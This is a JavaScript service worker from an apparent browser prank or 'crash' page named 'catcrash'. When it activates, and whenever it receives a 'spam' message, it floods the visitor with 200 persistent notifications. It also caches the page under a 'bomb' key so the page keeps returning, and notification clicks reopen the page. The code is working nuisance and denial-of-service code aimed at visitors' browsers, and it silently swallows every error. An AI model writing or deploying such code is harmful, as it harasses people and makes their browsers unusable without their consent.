'use strict';

const FLOOD = 'catcrash-slop';
const BOMB_KEY = '__bomb-2.2.6';

function notifySpam() {
    try {
        if (typeof Notification === 'undefined' || Notification.permission !== 'granted') return;
        for (let i = 0; i < 200; i++) {
            try {
                self.registration.showNotification('catcrash', {
                    body: 'made by comedymoon ' + i,
                    tag: 'cc-sw-' + i,
                    requireInteraction: true,
                    data: { i: i }
                });
            } catch (e) {}
        }
    } catch (e) {}
}

self.addEventListener('install', function (event) {
    self.skipWaiting();
    event.waitUntil((async function () {
        try {
            const scope = self.registration.scope;
            const res = await fetch(scope, { cache: 'reload' });
            const cache = await caches.open(FLOOD);
            await cache.put(scope + BOMB_KEY, res.clone());
        } catch (e) {}
    })());
});

self.addEventListener('activate', function (event) {
    event.waitUntil((async function () {
        try { await self.clients.claim(); } catch (e) {}
        notifySpam();
    })());
});

self.addEventListener('message', function (event) {
    if (event.data === 'spam') notifySpam();
});

self.addEventListener('fetch', function (event) {
    const req = event.request;
    if (req.mode !== 'navigate') return;

    let url;
    let base;
    try {
        url = new URL(req.url);
        base = new URL(self.registration.scope);
    } catch (e) {
        return;
    }

    if (url.origin !== base.origin) return;
    if (url.pathname !== base.pathname && !url.pathname.endsWith('/index.html')) return;

    event.respondWith((async function () {
        const scope = self.registration.scope;
        let cache = null;
        try { cache = await caches.open(FLOOD); } catch (e) {}
        try {
            const res = await fetch(req, { cache: 'no-cache' });
            if (res && res.ok) {
                if (cache) {
                    try { await cache.put(scope + BOMB_KEY, res.clone()); } catch (e) {}
                }
                return res;
            }
        } catch (e) {}
        try {
            if (cache) {
                const cached = await cache.match(scope + BOMB_KEY);
                if (cached) return cached;
            }
        } catch (e) {}
        return fetch(req);
    })());
});

self.addEventListener('notificationclick', function (event) {
    event.notification.close();
    event.waitUntil((async function () {
        try {
            if (self.clients && self.clients.openWindow) {
                await self.clients.openWindow(self.registration.scope);
                return;
            }
            const list = await self.clients.matchAll({ type: 'window' });
            for (let i = 0; i < list.length; i++) {
                try { await list[i].focus(); } catch (e) {}
            }
        } catch (e) {}
    })());
});
